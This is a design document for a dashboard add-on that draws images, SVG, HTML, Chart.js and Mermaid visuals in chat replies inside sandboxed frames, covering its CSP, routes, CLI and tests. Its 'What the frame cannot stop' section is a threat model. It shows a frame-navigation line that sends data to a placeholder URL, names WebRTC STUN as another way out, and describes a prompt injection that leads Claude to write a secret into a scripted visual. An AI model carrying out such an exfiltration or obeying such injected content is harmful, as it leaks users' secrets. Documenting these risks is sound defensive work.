# Chat visuals: images, diagrams, charts and HTML in replies

The `chat-visuals` add-on ([`README.md`](README.md)): what a reply in the dashboard's chat shows beside its markdown, levels B (an image file) to D of [`../terminal-and-chat.md`](../core/terminal-and-chat.md), "Rich content in replies".
The `chat-visuals` skill (`skills/chat-visuals/SKILL.md`) tells an agent how to write them.

| Level | What the reply writes | Drawn as |
| --- | --- | --- |
| **B. Image files** | `::visual{file="x.png" title="..."}` on its own line | The image (png, jpeg, webp, gif, at most 5 MB), click to enlarge |
| **C. Static visuals** | An `svg` fence; an `html preview` fence | In a frame with an empty `sandbox`: the markup is sanitized as an HTML doc is (no scripts, forms or outside URLs), an SVG's height follows its viewBox, and a **Source** fold shows the text |
| **D. Scripted visuals** | `::visual{file="x.html" title="..."}`; a `mermaid` fence | In a frame that may run inline scripts and the dashboard's own Chart.js and Mermaid, with no network |

## What it draws

- **Visual files.** `::visual{file="<name>" title="<what it shows>"}` on a line of its own names a file in `<data folder>/plans/<root plan>/chat-visuals/` (a sub plan shows its root plan's). A project's chat has its own folder, `<data folder>/projects/<id>/chat-visuals/` (`chat-visual.ts add --project <id>`), and its visuals are served by the same routes with `project:<id>` as the page. The folder a page shows is the one of the session its chat shows: on a plan page that is `mainSessionFor(plan)`, so a plan with no live plan session shows its project's visuals.
  `bun "$AGENT_PLANNER_HOME/apps/cli/chat-visual.ts" add <file>... --trace new [--plan <id> | --project <id>]` copies files there: plain names (letters, digits, `.` `_` `-`), `.html` up to 512 KB, images up to 5 MB, at most 8 per add, never replacing a file; it is traced as `visual.add`.
  A reply shows at most 8 visuals; the rest read "(N more visuals not shown: a reply shows at most 8)".
  A missing file reads "(image not found: <name>)".
  The folder is part of the plan's committed data like `docs/`.
  The `chat-visuals` skill (`skills/chat-visuals/SKILL.md`) tells an agent how to write them.
- **The scripted frame (level D).** `<iframe sandbox="allow-scripts">`, never with `allow-same-origin`, so the page inside has a `null` origin: it cannot read the dashboard's page, its storage or its API, and fetches nothing by itself (`connect-src 'none'`; but see "What the frame cannot stop").
  Its address is `/chat-visual/<plan>/<file.html>` (the file plus a small script that reports its height) or the fixed `/chat-visual/mermaid`, each with this CSP, built from the origin it is served on: `sandbox allow-scripts; default-src 'none'; script-src <origin>/vendor/ 'unsafe-inline'; style-src 'unsafe-inline'; img-src data:; connect-src 'none'; frame-ancestors <origin>`.
  So a visual runs its own inline scripts and `/vendor/chart.js` or `/vendor/mermaid.js` (built by `bun run build` from the exact `chart.js` and `mermaid` versions of `apps/web/package.json`; the page app never loads them), and loads no other resource.
  The mermaid page gets the diagram text by `postMessage` as plain text and draws it with Mermaid's strict security level.
  The frame reports its height by `postMessage` (clamped to 24-4000 px); the page accepts a message only from its own frame's window.
- **Expand** opens a visual full-size in the image lightbox, drawn with the same frame.
- **Dark mode.** An HTML visual keeps its author's colours: unless it declares `color-scheme: light dark` it shows on a white card.
- **What the frame cannot stop.** A scripted visual's script can send data out: it can navigate its own frame (`location = 'https://.../?d=...'`; the sandbox allows that with scripts, and the CSP has no `navigate-to`), or open a WebRTC connection to a STUN server, which `connect-src` does not cover.
  It still cannot read the page, its storage or the API, so what it can send is what its own file holds.
  Every chat session can write that file: hostile content can get Claude to read a secret, write it into `chat-visuals/x.html` (in `acceptEdits` or `auto` mode that write shows no card) and reply `::visual{file="x.html"}`, and the page runs it on its own.
  The user accepted this risk on 2026-11-23.
  `frame-ancestors <origin>` lets only the dashboard's own page frame a visual: no other site, local or not, can.

## How it plugs in

- **Page.** `replyParts` in `apps/web/ui/chat/chat-content.ts` cuts a reply into markdown and visuals (the `::visual` line and fence rules stay there, as math's parse rules stay in `markdown.ts`).
  `apps/web/ui/addons/chat-visuals/register.ts` registers two renderers with the page's registry: `chat-visual` (`ReplyVisual.svelte`: an image file through the chat's `ChatPicture`, anything else in `ChatVisual.svelte`), which `ReplyBody.svelte` asks for each visual, and `chat-visual-frame` (`ExpandedVisual.svelte`), which `apps/web/ui/docs/Lightbox.svelte` asks for a visual's Expand.
  The frames (`VisualFrame.svelte`, `ScriptedFrame.svelte`) and their addresses, messages and sizes (`visual-frames.ts`) are in the same folder.
- **Server.** `GET /api/chat-images/<page>/<file>` and `GET /chat-visual/...` are `apps/server/src/addons/chat-visuals/chat-visual.ts`, reached through `apps/server/src/addons/installed.ts`; their entries in `apps/server/src/route-table.ts` have the owner `chat-visuals`.
- **CLI.** `apps/cli/chat-visual.ts` stays the command; its body is `apps/cli/src/addons/chat-visuals/add.ts`, which it runs through `apps/cli/src/addons/installed.ts` (`runChatVisualCli`) after `offRefusal`.
- **Core.** The folder and its limits are `packages/core/src/storage/chat-visuals.ts`, which the CLI and the server share.

## Mermaid in card and doc bodies

- A ```` ```mermaid ```` fence in a review card, an ask card, a doc or a question card (anything drawn by `ui/docs/DocBody.svelte`, and an open card in the Review list, `ui/review/Pending.svelte`) is drawn as a diagram by the same `chat-visual` renderer as in a reply: `MarkdownBlock.svelte` asks the registry (`rendererFor('chat-visual')`) and hands it a `mermaid` visual part, so the frame, its sandbox (`allow-scripts`, never `allow-same-origin`), its CSP, the plain-text `postMessage`, Mermaid's strict security level and the no-network rule are exactly those of a chat reply, and no fourth kind of frame exists. The fence's source stays under a "Source" fold.
- Limits per body (`ui/docs/doc-blocks.ts`, `diagramBlocks`): the first 4 mermaid fences, each at most 5,000 characters; any other stays a plain code block.
- With the add-on off no renderer is handed out, so the fence is a plain code block, as in a reply.

## With the add-on off

- `replyParts` finds no visual: a `::visual` line stays a line of text and an `svg`, `html preview` or `mermaid` fence a code block (its info string cut to its first word, so `html preview` reads as `html`), as math off keeps the TeX source; neither renderer is handed out, so neither the reply nor the lightbox draws a frame.
- The route table skips its routes (`routeOn`, `offAddonRouteAt` in `apps/server/src/route-table.ts`), so `/api/chat-images/...` and `/chat-visual/...` answer the router's plain `404` by any method.
- `chat-visual.ts` prints `chat-visual.ts belongs to the chat-visuals add-on, which is off for this dashboard (addons.ts on chat-visuals)` and exits 3, before it loads its body or writes anything.
- The files in `chat-visuals/` stay where they are.

## Tests

- `apps/web/test/addons/chat-visuals/reply-visuals.test.ts`: the `::visual` line and fence rules, at most 8 visuals, the frames' addresses, messages and sizes, and the off state (a reply all markdown, no renderer handed out).
- `apps/server/test/addons/chat-visuals/routes.test.ts`: its URLs reach its routes while on, and while off no route and an off add-on's route (`offAddonRouteAt`).
- `apps/cli/test/addons/chat-visuals/cli-off.test.ts`: the entry asks the gateway first, and off it exits 3 with its one line.
- `apps/web/test/docs/html-sandbox.test.ts` fails if `allow-scripts` appears anywhere but `ScriptedFrame.svelte`, if `allow-same-origin` appears anywhere, or if any component but `HtmlDoc`, `VisualFrame` and `ScriptedFrame` makes a frame; `apps/web/test/main-session/chat-rendering.test.ts` fails on `{@html}` or a data-bound `src`, `href`, `style` or `srcdoc` in `ui/chat/` or `ui/addons/chat-visuals/`.
- `packages/core/test/main-session/chat-visuals.test.ts` (the folder and its limits), `e2e/main-session/chat-visual.test.ts` (`add`, the frame pages and their CSP) and `e2e/main-session/chat-images.test.ts` (the images route).
